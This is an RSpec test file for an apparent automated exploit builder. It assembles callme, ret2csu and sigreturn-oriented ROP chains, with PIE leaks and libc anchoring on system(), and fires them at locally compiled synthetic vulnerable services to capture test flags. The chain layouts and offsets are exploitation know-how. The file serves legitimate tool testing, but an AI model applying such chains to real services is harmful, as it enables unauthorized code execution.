# frozen_string_literal: true

require "lictor"
require "socket"
require_relative "support/vuln_server"

# The fact-driven delivery of the srop / callme / ret2csu families
# (L4a). The layout is DATA (a pack's build: section, here a synthetic
# one), every address a FACT (gadget/sym_addr/plt_addr read off the
# synthetic binary with nm) or base+offset over a leak. End-to-end
# against SYNTHETIC vulnerable services compiled in the spec - never an
# evaluation target, no real flag.
RSpec.describe Lictor::BuilderExecutor do
  let(:exec) { described_class.new }
  let(:flag_re) { 'FLAG\{[^}]+\}' }

  def pack_for(technique, layout)
    double(build: {"technique" => technique, "layout" => layout})
  end

  def run_exec(port, technique, facts, bin, pack, **opts)
    exec.execute(target: "127.0.0.1:#{port}", technique: technique, facts: facts,
      binary: bin, packs: [pack], flag_regex: flag_re, **opts)
  end

  describe "callme (three PLT-style calls, args through pop gadgets)" do
    let(:args) { %W[const:1229951820656388778 const:2459734758903692219 const:3689517697150995660] }
    let(:layout) do
      call = lambda do |fn|
        ["gadget:pop_rdi_ret", args[0], "gadget:pop_rsi_r15_ret", args[1], "const:0",
          "gadget:pop_rdx_ret", args[2], "plt_addr:#{fn}"]
      end
      [%w[padding measured_offset], ["chain", *call.call("callme_one"), *call.call("callme_two"), *call.call("callme_three")]]
    end

    before do
      @bin = VulnServer.callme
      o = ->(n) { VulnServer.sym_offset(@bin, n) }
      @facts = <<~F
        nx("true").
        pie("false").
        gadget("pop_rdi_ret", #{o.call("g_pop_rdi")}).
        gadget("pop_rsi_r15_ret", #{o.call("g_pop_rsi_r15")}).
        gadget("pop_rdx_ret", #{o.call("g_pop_rdx")}).
        plt_addr("callme_one", #{o.call("stage_one")}).
        plt_addr("callme_two", #{o.call("stage_two")}).
        plt_addr("callme_three", #{o.call("stage_three")}).
      F
      @server, @port, @th = VulnServer.serve(@bin)
    end

    after { VulnServer.stop(@server, @th) }

    it "assembles the three-call chain from facts and lands the flag" do
      result = run_exec(@port, "callme", @facts, @bin, pack_for("callme", layout))
      expect(result[:success]).to be(true), "callme did not land: #{result[:detail]} #{result[:output].inspect}"
      expect(result[:flag]).to eq("FLAG{synthetic_callme}")
    end

    it "fails loud (missing_primitive) when a gadget fact is absent" do
      facts = @facts.lines.reject { |l| l.include?("pop_rdx_ret") }.join
      result = run_exec(@port, "callme", facts, @bin, pack_for("callme", layout))
      expect(result[:executed]).to be(false)
      expect(result[:reason]).to eq(:missing_primitive)
      expect(result[:detail]).to include("pop_rdx_ret")
    end

    it "fails loud when a PLT fact is absent" do
      facts = @facts.lines.reject { |l| l.include?("callme_two") }.join
      result = run_exec(@port, "callme", facts, @bin, pack_for("callme", layout))
      expect(result[:reason]).to eq(:missing_primitive)
      expect(result[:detail]).to include("callme_two")
    end

    it "applies the decided constraints on EVERY chain word before the wire" do
      # the pop gadgets/PLT addresses of a non-PIE binary carry NUL high bytes
      result = run_exec(@port, "callme", @facts, @bin, pack_for("callme", layout),
        constraints: [{"kind" => "nul_free", "slot" => "chain", "width" => 8}])
      expect(result[:executed]).to be(false)
      expect(result[:reason]).to eq(:constraint_violated)
    end
  end

  describe "ret2csu (universal gadget: rdx/rsi/edi through the mov block)" do
    let(:layout) do
      [%w[padding measured_offset],
        ["chain", "gadget:csu_popper", "const:0", "const:1", "sym:fnptr",
          "const:305419896", "const:4919300635398299101", "const:6149083573645602542",
          "gadget:csu_mov"]]
    end

    before do
      @bin = VulnServer.ret2csu
      o = ->(n) { VulnServer.sym_offset(@bin, n) }
      @facts = <<~F
        nx("true").
        pie("false").
        gadget("csu_popper", #{o.call("csu_popper")}).
        gadget("csu_mov", #{o.call("csu_mov")}).
        sym_addr("fnptr", #{o.call("fnptr")}).
      F
      @server, @port, @th = VulnServer.serve(@bin)
    end

    after { VulnServer.stop(@server, @th) }

    it "assembles the csu chain from facts and lands the flag" do
      result = run_exec(@port, "ret2csu", @facts, @bin, pack_for("ret2csu", layout))
      expect(result[:success]).to be(true), "csu did not land: #{result[:detail]} #{result[:output].inspect}"
      expect(result[:flag]).to eq("FLAG{synthetic_csu}")
    end

    it "fails loud when the csu gadget fact is absent" do
      facts = @facts.lines.reject { |l| l.include?("csu_mov") }.join
      result = run_exec(@port, "ret2csu", facts, @bin, pack_for("ret2csu", layout))
      expect(result[:executed]).to be(false)
      expect(result[:reason]).to eq(:missing_primitive)
      expect(result[:detail]).to include("csu_mov")
    end

    it "fails loud when the function-pointer cell has no sym_addr fact" do
      facts = @facts.lines.reject { |l| l.include?("fnptr") }.join
      result = run_exec(@port, "ret2csu", facts, @bin, pack_for("ret2csu", layout))
      expect(result[:reason]).to eq(:missing_primitive)
      expect(result[:detail]).to include("fnptr")
    end
  end

  describe "srop (a forged sigreturn frame)" do
    let(:layout) do
      [%w[padding measured_offset],
        %w[chain gadget:sigreturn],
        ["sigframe", "rip=gadget:syscall", "rax=const:1", "rdi=const:1",
          "rsi=sym:flagstr", "rdx=const:21", "rsp=sym:scratch+256"]]
    end

    describe "non-PIE (every address a fact)" do
      before do
        @bin = VulnServer.srop
        o = ->(n) { VulnServer.sym_offset(@bin, n) }
        @facts = <<~F
          nx("true").
          pie("false").
          gadget("sigreturn", #{o.call("g_sigret")}).
          gadget("syscall", #{o.call("g_syscall")}).
          sym_addr("flagstr", #{o.call("flagstr")}).
          sym_addr("scratch", #{o.call("scratch")}).
        F
        @server, @port, @th = VulnServer.serve(@bin)
      end

      after { VulnServer.stop(@server, @th) }

      it "forges the frame from facts and lands the flag" do
        result = run_exec(@port, "srop", @facts, @bin, pack_for("srop", layout))
        expect(result[:success]).to be(true), "srop did not land: #{result[:detail]} #{result[:output].inspect}"
        expect(result[:flag]).to eq("FLAG{synthetic_srop}")
      end

      it "fails loud when the sigreturn gadget fact is absent" do
        facts = @facts.lines.reject { |l| l.include?("sigreturn") }.join
        result = run_exec(@port, "srop", facts, @bin, pack_for("srop", layout))
        expect(result[:executed]).to be(false)
        expect(result[:reason]).to eq(:missing_primitive)
        expect(result[:detail]).to include("sigreturn")
      end

      it "fails loud when a frame register's source fact is absent" do
        facts = @facts.lines.reject { |l| l.include?("flagstr") }.join
        result = run_exec(@port, "srop", facts, @bin, pack_for("srop", layout))
        expect(result[:reason]).to eq(:missing_primitive)
        expect(result[:detail]).to include("flagstr")
      end

      it "applies the decided constraints over the frame's resolved words" do
        result = run_exec(@port, "srop", @facts, @bin, pack_for("srop", layout),
          constraints: [{"kind" => "nul_free", "slot" => "frame", "width" => 8}])
        expect(result[:reason]).to eq(:constraint_violated)
      end
    end

    describe "PIE: leak -> AddressSpace -> frame, one connection" do
      let(:pie_layout) do
        [%w[padding measured_offset],
          %w[chain leak:g_sigret],
          ["sigframe", "rip=leak:g_syscall", "rax=const:1", "rdi=const:1",
            "rsi=leak:flagstr", "rdx=const:21", "rsp=leak:scratch"]]
      end

      before do
        @bin = VulnServer.srop_pie_leak
        o = ->(n) { VulnServer.sym_offset(@bin, n) }
        @facts = %w[vuln g_sigret g_syscall flagstr scratch].map { |n| %(sym_addr("#{n}", #{o.call(n)}).\n) }.join +
          %(pie("true").\n)
        @server, @port, @th = VulnServer.serve(@bin)
      end

      after { VulnServer.stop(@server, @th) }

      it "computes every frame address base+offset from the volunteered leak and lands the flag" do
        result = run_exec(@port, "srop", @facts, @bin, pack_for("srop", pie_layout))
        expect(result[:success]).to be(true), "PIE srop did not land: #{result[:detail]} #{result[:output].inspect}"
        expect(result[:flag]).to eq("FLAG{synthetic_srop}")
      end

      it "reports missing_primitive when a frame target has no static offset fact" do
        facts = @facts.lines.reject { |l| l.include?("flagstr") }.join
        result = run_exec(@port, "srop", facts, @bin, pack_for("srop", pie_layout))
        expect(result[:executed]).to be(false)
        expect(result[:reason]).to eq(:missing_primitive)
        expect(result[:detail]).to include("flagstr")
      end
    end
  end

  describe "libc_offset anchoring (unit level over a scripted Stage service)" do
    # A stub service (NOT a vulnerable binary): it leaks a libc pointer,
    # then answers the flag iff the strike carries the expected computed
    # libc address - proving the executor anchored libc from libc_offset
    # facts. Covers the libc-leak arithmetic the compiled servers cannot
    # (the libc symbol vocabulary is closed to generic names).
    def stub(leak_addr, expect_word)
      server = TCPServer.new("127.0.0.1", 0)
      th = Thread.new do
        cli = server.accept
        cli.write("puts() at 0x#{leak_addr.to_s(16)}\n")
        data = cli.readpartial(4096)
        cli.write(data.include?([expect_word].pack("Q<")) ? "FLAG{stub_libc}\n" : "nope\n")
        cli.close
      rescue
        nil
      end
      [server, server.addr[1], th]
    end

    let(:bin) { VulnServer.ret2win }
    let(:layout) { [%w[padding measured_offset], %w[chain leak:system]] }

    it "anchors libc on the leaked puts and strikes base+libc_offset(system)" do
      base = 0x7f0000100000
      server, port, th = stub(base + 0x80e50, base + 0x50d70)
      facts = %(glibc_minor(36).\nlibc_offset("puts", 36, 527952).\nlibc_offset("system", 36, 331120).\n)
      result = run_exec(port, "srop", facts, bin, pack_for("srop", layout))
      server.close
      th.kill
      expect(result[:success]).to be(true), "libc anchoring failed: #{result[:detail]} #{result[:output].inspect}"
    end

    it "refuses to guess among several glibc minors (base_unresolved/missing, loud)" do
      server, port, th = stub(0x7f0000180e50, 0)
      facts = %(libc_offset("puts", 36, 527952).\nlibc_offset("puts", 35, 524288).\nlibc_offset("system", 36, 1).\n)
      result = run_exec(port, "srop", facts, bin, pack_for("srop", layout))
      server.close
      th.kill
      expect(result[:executed]).to be(false)
      expect(%i[base_unresolved missing_primitive]).to include(result[:reason])
    end
  end
end
